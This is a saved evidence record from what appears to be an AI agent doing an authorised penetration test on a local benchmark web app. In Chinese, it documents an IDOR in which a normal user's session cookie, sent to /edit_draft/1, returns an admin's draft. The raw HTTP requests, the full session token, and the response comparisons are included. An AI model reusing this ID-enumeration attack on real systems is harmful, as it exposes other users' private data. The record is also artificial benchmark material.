# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","artifact_path":"/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261214-131651_pid1459893/aispace/1521_session_20261214_90254/task_plan-task63c3fdc6-32e0-498b-a3f9-d98baad50298_idor_越权验证读取他人与_admin_草稿/tool_calls/1_do_http_request_idor_diff_full_packets/combined_output.txt","command":"GET /edit_draft/1 ; GET /edit_draft/2 ; GET /edit_draft/99 (same normal-user Cookie session=.eJwlzjkO..., concurrent=1)","evidence_content":"IDOR 响应差异对照（本 attempt 一手 HTTP 报文，攻击者身份 = 普通账号 raideruser01，concurrent=1 顺序发送）。\n\n请求 1（越权对象）：\nGET /edit_draft/1 HTTP/1.1\nHost: 127.0.0.1:5003\nCookie: session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimEqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_2aU7w87yjB-.axTwYw.2VfkHzjeYMYaNU6dw1Ss4_Gc-JA\n响应：HTTP/1.1 200 OK / Server: Werkzeug/3.0.6 Python/3.8.17 / Content-Type: text/html; charset=utf-8 / **Content-Length: 1869**\n正文关键字段：form action=/edit_draft/1，`\u003cinput ... name=\"title\" value=\"admin_draft\"\u003e`，content textarea 为空。\n\n请求 2（自身对照对象）：\nGET /edit_draft/2 HTTP/1.1（同一 Cookie）\n响应：HTTP/1.1 200 OK / Content-Length: 1970\n正文关键字段：form action=/edit_draft/2，title=\"raideruser01 baseline draft\"，content=\"Baseline draft created by raideruser01 for IDOR testing. marker=raideruser01-baseline\"\n\n请求 3（不存在对象对照）：\nGET /edit_draft/99 HTTP/1.1（同一 Cookie）\n响应：HTTP/1.1 404 NOT FOUND / Content-Length: 207（标准 404 页）\n\n多包汇总（Results Summary Table）：\n1 | /edit_draft/1  | 200 | 1869\n2 | /edit_draft/2  | 200 | 1970\n3 | /edit_draft/99 | 404 | 207\nstatus_code_distribution={\"200\":2,\"404\":1}，transport_error_count=0\noutput_file=/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261214-131651_pid1459893/temp/http-results-1781203811.txt\n\n差异结论：同一普通用户会话下，ID=1 与 ID=2 均返回 200 且各自渲染不同 title/content，长度差 1970-1869=101 字节；ID=99 返回 404，证明 200/404 分界来自对象存在性而非会话失效。ID=1 的 title=\"admin_draft\" 不属于 raideruser01，服务端未做对象级属主校验 → IDOR 成立，可越权读取管理员草稿。","evidence_id":"idor_response_diff","identifier":"save_idor_diff_http_exchange","tool_call_id":"call_01_8mq2udjvtc4oxmtm9xl6h3ol","tool_name":"do_http_request"}
```

